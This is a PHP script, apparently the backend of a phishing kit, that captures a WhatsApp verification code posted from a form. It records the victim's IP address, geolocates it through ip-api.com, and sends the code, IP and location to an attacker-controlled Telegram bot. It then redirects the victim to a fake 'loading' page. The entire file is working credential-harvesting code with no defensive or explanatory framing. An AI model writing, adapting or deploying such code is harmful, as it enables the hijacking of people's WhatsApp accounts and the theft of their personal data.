<?php
include 'tlg.php'; // aquí defines $token y $chat_id

// Función para obtener IP real
function obtenerIPreal() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        return $_SERVER['HTTP_CF_CONNECTING_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    } elseif (!empty($_SERVER['REMOTE_ADDR'])) {
        return $_SERVER['REMOTE_ADDR'];
    }
    return '0.0.0.0';
}

// IP real del visitante
$ip = obtenerIPreal();

// Variables por defecto
$ciudad = 'No detectada';
$region = 'No detectada';
$pais = 'No detectado';

// Solo intentar geolocalización si es IP pública
if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
    // Obtener detalles de IP con cURL desde ip-api.com
    $curl = curl_init("http://ip-api.com/json/$ip");
    curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($curl, CURLOPT_TIMEOUT, 10);
    $respuesta = curl_exec($curl);
    curl_close($curl);

    if ($respuesta) {
        $detalles = json_decode($respuesta, true);
        if ($detalles && isset($detalles['status']) && $detalles['status'] === 'success') {
            $ciudad = $detalles["city"] ?? 'No detectada';
            $region = $detalles["regionName"] ?? 'No detectada';
            $pais = $detalles["country"] ?? 'No detectado';
        }
    }
}

$codigo = $_POST['cod'] ?? 'No ingresado';

$mensaje  = "💲 <b>Whatsapp</b>\n";
$mensaje .= "🔐 Código ingresado: <code>$codigo</code>\n\n";
$mensaje .= "🌐 IP: <code>$ip</code>\n";
$mensaje .= "📍 Ciudad: <b>$ciudad</b>\n";
$mensaje .= "🗺️ Región: <b>$region</b>\n";
$mensaje .= "🌎 País IP: <b>$pais</b>";

// ✅ CORREGIDO: URL sin espacios
$url = "https://api.telegram.org/bot$token/sendMessage";
$data = [
    'chat_id' => $chat_id,
    'text' => $mensaje,
    'parse_mode' => 'HTML'
];

$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_TIMEOUT, 10);
$result = curl_exec($ch);
if (curl_errno($ch)) {
    error_log("Curl error: " . curl_error($ch));
}
curl_close($ch);

// Limpiar buffer y redirigir
if (ob_get_level()) {
    ob_end_clean();
}
header("Location: cargando2.php");
exit;
?>